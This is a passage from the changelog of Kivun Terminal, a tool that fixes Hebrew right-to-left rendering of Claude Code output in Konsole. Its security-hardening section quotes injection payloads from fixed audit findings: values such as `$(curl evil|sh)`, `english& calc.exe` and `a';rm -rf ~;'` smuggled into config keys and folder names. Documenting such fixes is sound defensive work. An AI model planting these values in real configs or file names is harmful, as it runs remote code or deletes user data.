xxd ~/.local/state/kivun-terminal/bidi-raw-dump.bin | head -40

# Stream size per session (look for the markers):
grep -c '=== session ' ~/.local/state/kivun-terminal/bidi-raw-dump.bin
```

## [1.1.9] - 2026-04-27

Defensive guardrail with built-in measurement: the wrapper now strips explicit Unicode directional controls from Claude's upstream stream so the wrapper is the only source of directionality information reaching Konsole. Default mode is `auto` — strip silently, but log the first detection per session to a side file so we can tell whether stream pollution is actually happening in real installs (vs. all rendering bugs being Konsole's fault).

### Added

- **`KIVUN_BIDI_STRIP_INCOMING` config option** (default `auto`) — strips embedding controls (`U+202A` LRE, `U+202B` RLE, `U+202C` PDF, `U+202D` LRO, `U+202E` RLO) and isolate controls (`U+2066` LRI, `U+2067` RLI, `U+2068` FSI, `U+2069` PDI) from Claude's stream before the wrapper processes it. Preserves `U+200E` LRM and `U+200F` RLM since the wrapper itself injects RLM at line-start. Modes:
  - `off` — passthrough; controls reach the terminal as-is
  - `auto` — strip + count + log a single line on first detection (default)
  - `on` — strip + count + log every chunk where stripping happened (verbose; useful when investigating a specific render bug)
- **Side diagnostic log at `~/.local/state/kivun-terminal/bidi-strip.log`** — overridable via `KIVUN_BIDI_LOG_FILE`, follows XDG state-dir convention. Lets us answer "is Claude actually polluting the stream?" from real-user installs without a packet capture. Silent by default — only writes when something is actually stripped.
- **Regression test suite** (`kivun-claude-bidi/test/strip-incoming.test.js`, 12 tests) covering all three modes, every char in both stripped ranges, LRM/RLM preservation, cumulative cross-chunk counting, log-write semantics, and non-interference with the v1.1.8 strip-bullet pipeline.

### Why this is `auto` not `on` by default

If most observed Claude output contains zero directional controls, the strip is a no-op in practice — the value of leaving it on is the side log. The framing here is "guardrail with measurement, not a fix": before adding more wrapper heuristics for mixed-content positioning, we want evidence about whether the upstream stream is even contributing to the problem. After a few weeks of real-world use, the log file content tells us either "yes, refine the wrapper" or "no, blame Konsole and stop tweaking the wrapper."

### Closed without merging

- **PR #47 — `experiment/rli-pdi-isolates`** (RLI/PDI isolate wrapping for mixed-content LTR-run positioning). Hypothesis was that wrapping Claude's English/code runs in `U+2067` RLI / `U+2069` PDI would give Konsole's BiDi engine enough hint to position them correctly inside Hebrew paragraphs. User testing on Konsole 23.x showed the isolates regressed the v1.1.8 strip-bullet behavior (Hebrew bullet lines went back to LTR). Conclusion: Konsole 23.x's BiDi engine cannot correctly handle the isolate marks; mixed-content LTR-run positioning remains a known limitation pending Konsole 24.04+ from a future Ubuntu LTS.

## [1.1.8] - 2026-04-26

Workaround for the Konsole 23.x bullet-LTR rendering bug. Hebrew bullet lines from Claude (lines starting with `●`) were rendering with the bullet stuck on the LEFT side of the screen on Ubuntu 24.04 LTS, even though the wrapper correctly injected RLM at line-start. Empirical investigation traced this to Konsole 23.x's BiDi engine classifying the leading `●` as a direction-anchoring neutral and refusing to flip the line RTL.

### Added

- **`KIVUN_BIDI_STRIP_BULLET` config option** (default `on` in v1.1.8) — strips the leading `●` from any line whose first strong char is Hebrew. With no neutral preceding the Hebrew, Konsole's "first non-whitespace char wins" picks Hebrew and renders the line right-aligned. Trade-off: visible `●` disappears on Hebrew bullet lines (indentation stays). English bullet lines unaffected. Set to `off` in `config.txt` if you're on Konsole 24.04+ and want bullets back.
- **Regression test suite** (`kivun-claude-bidi/test/strip-bullet.test.js`, 7 tests) pinning the strip behavior across env values and edge cases.

### Known limitation

Mixed RTL/LTR content positioning on Konsole 23.x doesn't always follow Unicode UAX #9 — LTR runs (English, numbers) inside RTL paragraphs may appear in unexpected visual positions (e.g., `React 19` lands at column 1 from the right instead of column 4). This is a Konsole BiDi engine issue; an experimental `KIVUN_BIDI_USE_ISOLATES=on` option is on the `experiment/rli-pdi-isolates` branch ([PR #47](https://github.com/noambrand/kivun-terminal-wsl/pull/47)) as a possible workaround. Expected to fully resolve when Ubuntu ships Konsole 24.04+ in apt.

## [1.1.7] - 2026-04-26

Two related Konsole/VcXsrv UX fixes plus the bilingual hero and statusline polish that hitchhiked on the cut.

### Fixed

- **Closing the launcher cmd window no longer kills the live Claude session.** Previous launch was `konsole ... &`, which made Konsole a child of the wsl-spawned bash; closing the small cmd.exe launcher window SIGHUP'd Konsole and tore down whatever Claude session was in flight. Konsole is now wrapped in `setsid` so it detaches from the launcher process group and survives the cmd.exe close.

### Added

- **Branded window icon over VcXsrv.** Konsole sets only an empty `_NET_WM_ICON_NAME`, so VcXsrv was falling back to its own X glyph in the taskbar. After the WID is known, `payload/kivun-launch.sh` now invokes the new `payload/kivun-set-icon.py` to write a real `_NET_WM_ICON` via python-xlib (4 sizes 16/32/48/64, ARGB pixels, source PNG background removed via corner floodfill). Best-effort: skips silently if `python3-xlib` / `python3-pil` / the source PNG are missing. The Windows installer (`installer/Kivun_Terminal_Setup.nsi`) now auto-installs `python3-xlib` and `python3-pil` so this path works out of the box.
- **Bilingual He/En README hero** ([PR #38](https://github.com/noambrand/kivun-terminal-wsl/pull/38)) — the top-of-page hero now sells features in both languages instead of just brand.

### Changed

- **Statusline padding bumped to `padding=1`** ([PR #42](https://github.com/noambrand/kivun-terminal-wsl/pull/42)) so the status line breathes a bit more inside Konsole.

## [1.1.6] - 2026-04-26

Active path discovery for `claude`. After absolute slots miss, the launcher and the wrapper now ask the login shell where Claude lives instead of giving up — so users with `nvm`, `pnpm`, `yarn-global`, `snap`, or corporate-managed installs are not forced to set `KIVUN_CLAUDE_BIN`.

### Fixed

- **`bash -lc "command -v claude"` fallback in launcher and wrapper** ([PR #37](https://github.com/noambrand/kivun-terminal-wsl/pull/37)). After v1.1.5 narrowed the presence check to a deterministic absolute-path chain (`~/.local/bin/claude` → `/usr/local/bin/claude` → `/usr/bin/claude`), users with non-standard installs hit a "claude not found" / re-install loop because their actual binary lived under `~/.nvm/...` or `~/.local/share/pnpm/` etc. Both `payload/kivun-terminal.bat` (Windows) and `kivun-claude-bidi/lib/resolve-claude-bin.js` (wrapper resolver) now run `bash -lc "command -v claude"` as a final discovery step before declaring Claude missing.
- **Bash launcher reads `VERSION` dynamically** ([PR #35](https://github.com/noambrand/kivun-terminal-wsl/pull/35)) so the launch log no longer prints a stale `v1.0.6` tag after upgrades.

### Changed

- **`docs/VCXSRV_TROUBLESHOOTING.md`** clarifies that VcXsrv-unreachable is usually fine on modern Windows 11 — WSLg covers the same surface ([PR #36](https://github.com/noambrand/kivun-terminal-wsl/pull/36)).

## [1.1.5] - 2026-04-26

Stop reinstalling Claude on every launch.

### Fixed

- **Presence check no longer triggers a fresh `curl ... | bash` install on every launch** ([PR #34](https://github.com/noambrand/kivun-terminal-wsl/pull/34)). The old check was `bash -c "command -v claude"` — a non-login bash that does not source `~/.profile`, so `~/.local/bin` (where the official `claude.ai/install.sh` curl installer drops the binary) was not on `PATH`. Result: Claude was always reported "missing" and the v1.1.1 auto-install path fired again on every launch. Replaced with an absolute-path `test -x` chain over `~/.local/bin/claude`, `/usr/local/bin/claude`, `/usr/bin/claude`. Same fix applied in the wrapper resolver `kivun-claude-bidi/lib/resolve-claude-bin.js` so the wrapper agrees with the launcher about whether Claude exists.

### Changed

- **Hebrew README polish (multiple iterations).** PRs #18–#33 covered RTL on the Smart App Control note, arrow direction in RTL contexts, the new `docs/HEBREW_RTL_GITHUB.md` contributor guide, flag-image rendering on Windows GitHub, language-pill table layout, Hebrew section parity with English, working LinkedIn badge, and the corrected Claude Desktop comparison.

## [1.1.4] - 2026-04-26

### Fixed

- **Konsole user detection + `:run_direct` claude PATH** ([PR #17](https://github.com/noambrand/kivun-terminal-wsl/pull/17)).

## [1.1.3] - 2026-04-25

### Changed

- **Launcher installs Claude without asking `[Y/N]`** ([PR #16](https://github.com/noambrand/kivun-terminal-wsl/pull/16)). The v1.1.1 auto-install prompt was friction users were always going to answer `Y` to; collapsed to an automatic install with the same loud logging.

## [1.1.2] - 2026-04-25

Maintenance release between v1.1.1 and v1.1.3 (no user-facing PR notes attached to the GitHub release).

## [1.1.1] - 2026-04-25

### Fixed

- **Launcher no longer invokes `claude` after detecting it is missing in WSL.** Prior behavior on a clean WSL install (Claude Code not yet installed inside Ubuntu): the launcher printed `ERROR - Claude Code not found in Ubuntu`, then logged `INFO - Falling back to direct Claude execution in terminal`, then ran the exact same WSL invocation that just failed. The result was `bash: claude: command not found` and a launcher that ended on a crash instead of a help message. The "fallback" was a lie — it went through the same WSL shell that had just reported Claude missing. The presence check in `kivun-terminal.bat` now either leads to a successful auto-install path or a clean exit with real manual instructions; the `:run_direct` block is gated by a new `CLAUDE_IN_WSL` flag and refuses to run when Claude is known-missing.

### Added

- **Optional one-shot Claude Code auto-install inside Ubuntu when missing.** When the WSL presence check fails, the launcher now prints a clear explanation (including "Windows-side Claude Code does NOT work here - Konsole runs in WSL") and prompts the user to install Claude Code inside Ubuntu. On `Y`, it runs the official `curl -fsSL https://claude.ai/install.sh | bash` installer as root (avoiding sudo-TTY hangs), with a `apt-get install nodejs npm + npm install -g @anthropic-ai/claude-code` fallback if the curl installer fails. Matches the installer NSI's existing two-step strategy so behavior is identical whether the user runs the full installer or hits a missing-Claude state on launch.
- **`claude --version` captured to LAUNCH_LOG.txt** after a successful auto-install, so future bug reports include the exact Claude Code version the user has.

### Changed

- **"NOT FOUND" message points at the official `curl` installer, not the deprecated `npm install -g @anthropic-ai/claude-code`.** Per [Anthropic's current docs](https://docs.claude.com/en/docs/claude-code/setup), the npm-global path is deprecated. The installer NSI already uses the curl script primary with npm fallback; the launcher message was out of sync and told users to run the deprecated command. Now consistent.
- **Exit code 2 when Claude is absent and the user declines auto-install.** Previously the launcher would have crashed through `:run_direct` with whatever `claude` returned (typically 127). Now it exits deliberately with a distinguishable code so wrapping scripts can detect this specific state.
- **`docs/TROUBLESHOOTING.md`** "Claude Code: NOT FOUND" section rewritten to document v1.1.1 auto-install behavior and explicitly note that Windows-side Claude Code does not help because Konsole runs inside WSL.

### Known limitations

- The `:run_direct` label is still misleading (it runs Claude inside WSL, not natively on Windows). Keeping the name for v1.1.1 to keep the diff reviewable; rename planned for v1.2.0.

## [1.1.0] - 2026-04-23

### Added

- **BiDi wrapper (`kivun-claude-bidi`).** Wrapper that pipes Claude Code output through a state machine doing two complementary BiDi fixes:
  1. **Bracket every Hebrew run** with Unicode RLE (U+202B) / PDF (U+202C) - forces RTL direction within each run regardless of Konsole profile settings.
  2. **Inject RLM (U+200F) at the start of any line whose first strong char is RTL** - forces the whole line's paragraph direction to RTL, which fixes the Claude Code `● שלום` first-line bug where the bullet prefix would otherwise make Konsole pick LTR paragraph direction.
  Both fixes together mean Hebrew responses render right-aligned from the first line, not just from the second onward. Detection covers Hebrew block (U+0590–U+05FF) and Hebrew presentation forms (U+FB1D–U+FB4F). Lines whose first strong char is Latin (`Hello`, `def foo():`, etc.) get no RLM so English content stays left-aligned.
  - **Default: on.** Ships enabled so Hebrew in Claude Code output works without manual config edits. Disable by setting `KIVUN_BIDI_WRAPPER=off` in `%LOCALAPPDATA%\Kivun-WSL\config.txt` and relaunching.
  - **First enable** runs `npm install --production` inside WSL to build `node-pty` (~5–15 s, one-time). An install stamp (`.kivun-install-stamp`) under `node_modules/` gates subsequent launches to instant startup. Stamp invalidates if the shipped `package.json` is newer.
  - **Deploy target:** `~/.local/share/kivun-terminal/kivun-claude-bidi/` (WSL-native, not `/mnt/c/...`) so `node-pty` builds against real Linux paths and avoids the filesystem-performance / path-translation penalty of `/mnt/c`.
  - **Fallback:** if the key is `on` but the wrapper binary isn't reachable (missing install, failed `npm install`), the launcher logs a loud WARNING and runs unwrapped `claude` so the user never sees a silent launch failure.
  - **Installer packaging:** the `kivun-claude-bidi/` source tree ships under `$INSTDIR\kivun-claude-bidi\` (no `node_modules`; that's built on first enable). Uninstaller removes the tree recursively.
  - **Cross-platform parity (Mac + Linux):** the wrapper now ships in all three installers, not just Windows.
    - **Linux** (`linux/install.sh`): copies the wrapper source to `~/.local/share/kivun-terminal/kivun-claude-bidi/` and runs `npm install --production` once at install time. If npm isn't on PATH yet (Node was just installed in the same run and the user's shell hasn't re-resolved), the launcher's `ensure_wrapper_installed` retries on first launch - same `.kivun-install-stamp` pattern as the WSL launcher. Also fixes a latent bug: the launcher previously set `CLAUDE_EXEC` but the inner launch script invoked `claude` literally, so the wrapper was never actually used on Linux even when configured on.
    - **macOS** (`mac/build.sh` + `mac/scripts/postinstall`): the `.pkg` bundles the wrapper source under `scripts/kivun-claude-bidi/`; postinstall copies it to `/usr/local/share/kivun-terminal/kivun-claude-bidi/` and runs `npm install --production` as the real user (so `node-pty` builds against the correct arch - Intel vs Apple Silicon). The desktop `.command` shortcut now reads `KIVUN_BIDI_WRAPPER` from config and dispatches to the wrapper binary in three branches: default Terminal.app, iTerm2 respawn, and (no-op) WezTerm respawn.
    - Both inline `config.txt` templates (linux installer + mac postinstall) now seed `KIVUN_BIDI_WRAPPER=on`, matching the Windows default.
    - Existing uninstallers already remove the parent share directory, so the wrapper tree is cleaned up without changes to `linux/uninstall.sh` or `mac/uninstall.sh`.
  - **Test coverage:**
    - 18 injector unit fixtures (all passing) covering the HEAVY spec §7 core set (10 ship-blocking: ASCII baseline, pure Hebrew line, mixed-script, multiple runs, Hebrew-space-Hebrew, mid-run ANSI SGR, chunk boundary mid-Hebrew, chunk boundary mid-UTF-8 codepoint, newline inside run, 500-char paragraph) plus 8 extended (Hebrew-comma-Hebrew, Hebrew-period-English, Hebrew-in-parens, chunk mid-CSI, presentation forms, emoji, bracketed-paste, alt-screen toggle).
    - 3 capability-check + 5 terminal-detect tests.
    - End-to-end `test/smoke.sh` spawning the wrapper via node-pty against a fake-claude stand-in and asserting bracket placement in the captured output. 7/7 checks green.
  - **Architecture spec:** `docs/specs/CLAUDE_CODE_TASK_RTL_WRAPPER_HEAVY.md` (RLE/PDF embedding design, edge-case handling, fallback heuristics). Alternatives considered and rejected: RLI/PDI isolates (v2 candidate if we observe direction-leak artifacts), line-start RLM (MEDIUM spec, deferred - `docs/specs/CLAUDE_CODE_TASK_RTL_WRAPPER_MEDIUM_DEFERRED.md` for the decision trail), full xterm.js headless state machine (rejected as over-engineering).
  - **Integration gate status:** §1 of HEAVY requires three `printf` lines in a functioning Konsole to empirically confirm RLE/PDF rendering. Deferred to pre-tag per canary-gated-ship plan; see `docs/research/integration-gate-status.md` for the three acceptable paths and `docs/research/pty-probe-2026-04-23.zip` for the prototype decision trail.
  - **§1a LTR-island fixtures (added 2026-04-24):** 6 new tests in `test/ltr-island.test.js` covering Hebrew-dominant lines with embedded English tokens (the `קלט → Process → תוצאה`, `הפעלה של npm install אמורה לעבוד`, `קובץ config.txt נמצא ב-~/.local/share/`, and `שגיאה ב-line 42 של injector.js` cases plus two non-substitution checks for arrows and box-drawing chars). All 6 pass with the existing RLE/PDF-only algorithm — confirms LRI/PDI isolates are not needed. Total fixture count now 36/36 green.

- **`docs/specs/BIDI_ALGORITHM.md` (new).** Records the three BiDi algorithms considered (RLE/PDF only; RLE/PDF + LRI/PDI; full xterm.js-style state machine) and the evidence-based decision to ship Option A (RLE/PDF only). Also documents the §8 non-substitution rule and the tree-visual-on-Hebrew-lines limitation.

- **Bilingual README (English + Hebrew).** Root `README.md` now has language pill jump-links at the top (`English 🇬🇧` / `עברית 🇮🇱`), with the English content followed by a complete Hebrew mirror — not a machine translation. `<!-- REVIEW_HE -->` markers flag phrases for native-speaker review at PR time.

- **"Related projects in the RTL-for-AI-tools community" section** linking the three sibling userland fixes shipping today: [Adaptive-RTL-Extension](https://github.com/Lidor-Mashiach/Adaptive-RTL-Extension) by Lidor Mashiach (browser DOM), [rtl-for-vs-code-agents](https://github.com/GuyRonnen/rtl-for-vs-code-agents) by Guy Ronnen (VS Code webview), and this repo (terminal). Three disjoint surfaces, three independent userland fixes — itself a comment on how overdue the upstream BiDi work is.

### Non-goals (HEAVY §8 addition, 2026-04-24)

- **No character substitution.** Direction comes from BiDi markers only; arrows (`→ ← ↑ ↓`), box-drawing chars (`├ └ │ ─ ┌ ┐ ┘ ┤`), and other directionally-asymmetric glyphs pass through unchanged. Lidor Mashiach's browser extension swaps `→`↔`←` in Hebrew paragraphs (correct for DOM), but that would corrupt tree renderers and status indicators in Claude Code TUI output. Enforced by absence (no character-mapping table in `lib/injector.js`) plus a top-of-file comment to catch well-intentioned PRs.

### Changed

- **`payload/config.txt`** gains a `KIVUN_BIDI_WRAPPER` section (default `on`). Existing `config.txt` files from prior installs are preserved on upgrade - those users won't have the key at all, and the launcher treats missing = `off`. To pick up the new default, delete `%LOCALAPPDATA%\Kivun-WSL\config.txt` and rerun the installer.
- **`payload/kivun-launch.sh`** (WSL-side, invoked from `kivun-terminal.bat`) and **`linux/kivun-launch.sh`** (native-Linux launcher): conditional wrapper invocation based on `KIVUN_BIDI_WRAPPER`. Both launchers log the decision (`active` / `off` / `fallback WARNING`) so config drift is visible in `BASH_LAUNCH_LOG.txt` / `launch.log`.
- **Linux launcher** writes `CLAUDE_EXEC` to its `launch-env.sh` via `printf %q`, preserving the #2 security property from the v1.0.6 audit (no command-substitution re-evaluation of values coming from user-editable config).

### Notes

- **Default-on rationale.** Earlier draft had the wrapper opt-in with a v1.2.0 default-flip after a 4-week feedback window. Dropped that: user base is small, the feedback-window signal thin, and "Hebrew just works after install" is the product promise - requiring a config edit to get the fix contradicts that. Rollback path if wrapper breaks in the wild: single-line `KIVUN_BIDI_WRAPPER=off` edit documented in TROUBLESHOOTING; v1.1.1 hotfix flips the shipped default back if root-cause fix isn't ready in 48 hours. See `docs/specs/ROADMAP.md` for details.
- **Bullet-line fix verified empirically.** The `● שלום` first-line LTR bug from v1.0.6 is fixed in v1.1.0. Verification process: `docs/research/paragraph-direction-test.sh` run on a real KivunTerminal-profile Konsole tested 9 Unicode marker placements; only RLM at position 0 flipped the paragraph direction to RTL. RLE/RLI whole-line wraps did NOT flip paragraph direction (they only affect within-run embedding). The wrapper uses a line-start buffering loop to inject RLM at position 0 whenever the line's first strong char is Hebrew.
- **Still pending before tag:** integration gate §1 run on real Konsole, 1-day production canary on the lead dev's real Claude Code usage, `VERSION` bump 1.0.6 → 1.1.0.

## [1.0.6] - 2026-04-19

### Security hardening pass - 2026-04-21

Full independent security review of the mac, linux, and Windows installer surfaces. 19 findings triaged across 3 critical, 7 high, 6 medium, 3 low. 17 fixed, 1 narrowed, 1 partial, 3 deferred (code-signing).

**Critical**

- **Config-driven RCE in Linux launcher (`payload/kivun-launch.sh`).** The tmp launch-script heredoc was unquoted, so `CLAUDE_FLAGS=$(curl evil|sh)` in `config.txt` would embed a literal `$(...)` into the generated script which bash then executed at launch. Fix: heredoc is now `<<'LAUNCHEOF'` (no interpolation), config values are written to a separate `launch-env.sh` via `printf %q` and sourced by the inner script. Live-tested with a malicious payload - the `$(...)` now passes through to claude as 4 literal argv tokens and never executes.
- **macOS Automator Quick Action shell injection (`mac/scripts/postinstall`).** The workflow built a shell command from the right-clicked folder name and passed it to AppleScript `do script`. A folder named `x'; curl evil|sh; #` would execute. Fix: consolidated the 80-line duplicated workflow body down to a 20-line dispatcher that forwards via `printf %q` + AS double-escape to the desktop `.command` shortcut, which has injection-safe arg handling.
- **macOS postinstall sudoers `NOPASSWD:ALL`.** The Homebrew bootstrap temporarily wrote a sudoers file granting the user passwordless sudo for *all* commands for a 30–60s window; if SIGKILL'd or power-cut during that window, the file would persist indefinitely. Narrowed to `NOPASSWD: /usr/bin/true` (enough for Homebrew's `sudo -v` pre-flight, nothing more) + proactive stale-file sweep on every install + `at`-scheduled 15-minute fallback removal. If Homebrew ever needs real sudo it now fails loud instead of silently receiving root.

**High**

- **Default credentials removed from `payload/config.txt`.** Shipped `USERNAME=username` / `PASSWORD=password` defaults were flagged by secret-scanners (gitleaks, truffleHog, GitHub push-protection) and were also a terrible pattern. WSL Ubuntu account is now created interactively on first boot; no credential keys in the file. Matching updates in `docs/SECURITY.txt` and `docs/CREDENTIALS.txt`.
- **`payload/kivun-terminal.bat` - unquoted SET inside FOR body.** `set RESPONSE_LANGUAGE=%%b` let CMD parse the config value - a line `RESPONSE_LANGUAGE=english& calc.exe` would execute `calc.exe` during config load. All 5 keys now use the quoted form `set "K=%%b"`.
- **`payload/kivun-terminal.bat` - folder-name injection in WSL invocation.** `bash -l -c "cd '%WSL_PATH%'..."` interpolated the folder path into single-quotes - a folder named `a';rm -rf ~;'` escaped and executed `rm`. Now passes via environment: `wsl ... env KIVUN_DIR="%WSL_PATH%" bash -c 'cd "$KIVUN_DIR"'`.
- **`payload/kivun.xlaunch` - X11 access control disabled.** `ExtraParams="-ac"` + `DisableAC="True"` let any local process (any Windows user, any LAN peer through the firewall) connect to VcXsrv display `:0` and keylog/screengrab. Fixed: `-ac` removed, `DisableAC="False"`, and the WSL-side launcher now authorizes only the invoking UID via `xhost +si:localuser:$USER` instead of the blanket `xhost +local:`.
- **NSI installer - VcXsrv TEMP-dropper pattern removed.** The installer was doing `curl -o $TEMP\vcxsrv_installer.exe` followed by silent-exec - the exact 4-factor cluster (download-to-temp + silent-install + elevation + unsigned parent) that trips Defender/SmartScreen cloud heuristics. Auto-install is gone entirely; the installer now opens the official VcXsrv page in the user's browser and prompts them to install manually. The VcXsrv section is now optional (`Section /o`) instead of pre-selected.
- **NSI installer - `curl \| bash` for Claude Code replaced with download-then-run.** Mid-download network drop previously left bash parsing a truncated script. Now: `curl -o $T && [ -s "$T" ] && bash "$T"` with `set -o pipefail` so a failed curl can be detected. Same fix applied in the Linux installer.
- **NSI installer - dropped `RequestExecutionLevel admin`.** Installer writes entirely to `$LOCALAPPDATA\Kivun-WSL` (per-user) and `HKCU` - running elevated meant those writes landed in the elevating admin's hive under over-the-shoulder UAC, making the install invisible to the invoking user. Now runs as `user`; the one admin-required step (`wsl --install` when WSL isn't already set up) becomes a documented prerequisite with clear instructions to run `wsl --install` from admin PowerShell first, then re-launch our installer normally.

**Medium**

- **`mac/scripts/postinstall` iTerm2 fallback** had the same folder-name shell-injection pattern as the Automator workflow. Fixed with a POSIX `shell_quote` helper + AppleScript double-escape for the `write text` literal.
- **Language prompt double-wrapping** in the Automator workflow case block - it stored `LANG_PROMPT="--append-system-prompt \"...\""` and then passed it as `claude --append-system-prompt '$LANG_PROMPT'`, producing `--append-system-prompt --append-system-prompt "..."`. Resolved via the consolidation above: the new shared `payload/languages.sh` returns just the phrase, and the `.command` shortcut wraps it in `--append-system-prompt` itself.
- **`payload/configure-statusline.js` path-with-quote injection.** Using `'node "' + path + '"'` would break on a path containing `"` and inject into Claude Code's `settings.json.statusLine.command`. Switched to `'node ' + JSON.stringify(path)` - JSON-safe and shell-safe.
- **Config parsers missing trailing-newline guard.** `while IFS='=' read -r key value; do …; done` dropped the last line if the config file didn't end in `\n`. Added `|| [[ -n "$key" ]]` to both the Linux launcher and the mac `.command` parsers.
- **Launcher tmpfile TOCTOU.** `/tmp/kivun-claude-launch-$UID.sh` was in a world-writable sticky-bit dir; a malicious local user could pre-symlink it to `~/.bashrc` and have `cat >` clobber it. Moved to `${XDG_CACHE_HOME:-$HOME/.cache}/kivun-terminal/claude-launch.sh` (user-owned, 0700).

**Architectural improvements done in the same pass**

- **`payload/languages.sh`** - single source of truth for the 23-language prompt map, sourced by both the Linux launcher and the macOS `.command` shortcut. Replaced ~70 lines of duplicated case statements that had already drifted (different hyphen/underscore conventions; extra undocumented keys in the Automator path). Also removes one vector for the Automator-vs-shortcut drift problem.
- **`mac/uninstall.sh`** (100 lines, new) - removes desktop `.command`, Finder Quick Action, shell-rc `CLAUDE_CODE_STATUSLINE` export, `statusLine` entry from `~/.claude/settings.json` (via Python JSON edit), `/usr/local/share/kivun-terminal/` tree, pkg receipt, and any stale sudoers file. Deployed into the `.pkg` at `/usr/local/share/kivun-terminal/uninstall.sh`; also available standalone in the repo. Matches the Linux uninstaller's scope and UX.
- **Statusline SHA256 integrity check.** Build-time step generates `statusline.mjs.sha256`; both installers verify before `cp`. Mismatch logs an error and skips install rather than shipping a corrupted file silently. Defends against pkg-extraction corruption.
- **kdialog on KDE instead of zenity.** Linux installer detects `$XDG_CURRENT_DESKTOP` and installs `kdialog` on KDE/Plasma (saves ~30 MB of GTK dependencies that get pulled in by zenity, which doesn't matter to anyone outside our target audience - RTL+Konsole users are overwhelmingly KDE). The launcher tries `kdialog` first when `XDG_CURRENT_DESKTOP=KDE`.

**Deferred (require a code-signing certificate purchase, not a code change)**

- Signed Authenticode `Kivun_Terminal_Setup.exe` - Azure Trusted Signing ~$10/mo or a standard Authenticode cert. Once available, `build-windows.yml` needs a `signtool sign` step between build and release-attach.
- Pre-release submission to Microsoft Defender analysis at `https://www.microsoft.com/en-us/wdsi/filesubmission` to shrink the SmartScreen warning window for early downloaders.
- Signed uninstaller (same cert).

These three together close all remaining "unsigned installer" findings; they are all downstream of buying a cert.

### Phase 3 - Linux port - 2026-04-20

New `linux/` directory with a shell-script installer that covers the four major Linux package ecosystems (apt, dnf, pacman, zypper) and integrates with both GNOME Files (Nautilus) and KDE Dolphin.

- **`linux/install.sh`** - detects distro via `/etc/os-release`, picks the right package manager, installs `konsole`, `nodejs`, `git`, `xdotool`, `wmctrl`, and a color-emoji font. Installs Claude Code via `curl https://claude.ai/install.sh | bash` (skipped if `claude` is already on PATH). Runs as the invoking user; sudo is only requested for the package-install step (with a background keep-alive so the user isn't prompted repeatedly during long installs).
- **`linux/kivun-launch.sh`** - simplified launcher (no WSLg / VcXsrv paths): loads `~/.config/kivun-terminal/config.txt`, refreshes the Konsole profile with the current BiDi/color settings, runs `setxkbmap` for Alt+Shift keyboard toggle (X11 only - warns on Wayland), resolves the target folder (CLI arg → zenity/kdialog picker → `$HOME`), builds a tmp inner-script, and `exec`s Konsole with `--profile KivunTerminal --workdir $TARGET -e $TMP`. Passes Claude `--settings ~/.local/share/kivun-terminal/settings.json` so the statusline always finds the Linux-path `node` binary.
- **`linux/uninstall.sh`** - removes the launcher, Konsole profile, desktop entries, Nautilus script, and Dolphin service menu. Keeps system packages and asks before removing the color scheme or `config.txt`.
- **`linux/kivun-terminal.desktop`** - app-menu entry with `@@HOME@@` placeholder substituted at install time. Declares `MimeType=inode/directory` so it's discoverable as an "Open with" handler for folders, plus `Actions=OpenHome;OpenPicker` for jumplist-style right-click menus.
- **`linux/nautilus-script`** - GNOME Files right-click integration. Reads `NAUTILUS_SCRIPT_SELECTED_FILE_PATHS` (primary) and `NAUTILUS_SCRIPT_CURRENT_URI` (fallback for folder-background context); if the user right-clicked a file rather than a folder, drops to its parent dir.
- **`linux/dolphin-servicemenu.desktop`** - KDE Dolphin service menu using `X-KDE-Priority=TopLevel` so "Open with Kivun Terminal" appears directly on the context menu instead of buried under Actions.
- **`.github/workflows/build-linux.yml`** - CI job on `ubuntu-latest`: syntax-checks all scripts with `bash -n`, pre-installs the packages `install.sh` would otherwise fetch, dry-runs the installer end-to-end, verifies the expected artifacts landed under `$HOME/.local/`, then packages `linux/` + `payload/` + `LICENSE` + `VERSION` into `kivun-terminal-linux-<VER>.tar.gz`. Uploads as an Actions artifact + attaches to GitHub Release on tag push.
- **`linux/README.md`** - quickstart, config schema, supported distros table, Wayland keyboard caveat, uninstall instructions.

Design notes:

- **No WSL / VcXsrv code paths** - on Linux we have a real X11 or Wayland session. `kivun-launch.sh` is ~200 lines instead of ~500 on WSL.
- **Config file at `~/.config/kivun-terminal/config.txt`** (XDG-standard) rather than `~/Library/Application Support/…` (macOS) or `%LOCALAPPDATA%\Kivun-WSL\…` (Windows). Schema unchanged: same `RESPONSE_LANGUAGE`, `TEXT_DIRECTION`, `TERMINAL_COLOR`, `FOLDER_PICKER`, `CLAUDE_FLAGS` keys. New Linux-only `KEYBOARD_TOGGLE` (default `true`).
- **Konsole profile + ColorSchemeNoam** copied verbatim from the WSL build - same `BidiEnabled=true, BidiLineLTR=false` pair that gives Hebrew auto-detected right-alignment while English stays left-aligned.
- **Hebrew first-line limitation** - same upstream [#39881](https://github.com/anthropics/claude-code/issues/39881) issue documented in `README.md` with a link to 👍 it. Konsole handles the rest of the reply correctly.

### Phase 2 - macOS port - 2026-04-20

New `mac/` directory with a `pkgbuild`-based `.pkg` installer modeled on the reference project's postinstall (715 lines), rebranded to Kivun Terminal.

- **`mac/scripts/postinstall`** - installs Xcode CLT, Homebrew (with temp-sudoers fix for non-TTY `.pkg` context), Node, Git, Claude Code, statusline, config file, desktop `.command` shortcut with Finder folder picker + Terminal.app color theme, Finder Quick Action Automator workflow.
- **`mac/build.sh`** - local builder. Stages `statusline.mjs` + `configure-statusline.js` next to `postinstall` and runs `pkgbuild --nopayload --scripts mac/scripts`.
- **`.github/workflows/build-mac.yml`** - CI builder on `macos-latest`. Runs on tag push and manual dispatch, attaches the `.pkg` to GitHub Releases.
- **`mac/README.md`** - quickstart + config schema + build instructions.
- **Terminal choice** - new `MAC_TERMINAL=terminal|iterm2|wezterm` config key. Default `terminal`; when set to `iterm2` or `wezterm`, the desktop `.command` shortcut re-spawns into that emulator for better BiDi/RTL rendering.
- **Config schema** unified with the Windows build: same 23-language `RESPONSE_LANGUAGE`, `TERMINAL_COLOR`, `TEXT_DIRECTION`, `FOLDER_PICKER`, `CLAUDE_FLAGS` keys. `USE_VCXSRV` (Windows-only) is commented out and explicitly noted.
- Hyphen naming (e.g. `azeri-south`) aligned with the Windows build. Underscore variants still accepted in the case statement for backward compat with users migrating from the reference.

Phase 2 is build-only for now - the user doesn't have a Mac to smoke-test on, so verification runs via the GitHub Actions `macos-latest` runner. Phase 3 (Linux `install.sh`) is next.

### Post-release patches - 2026-04-20

Second-day patches applied to the 1.0.6 payload (version string still unchanged; rebuilt `Kivun_Terminal_Setup.exe`).

#### Features ported from `kivun-terminal` (the sibling native Windows + macOS project)

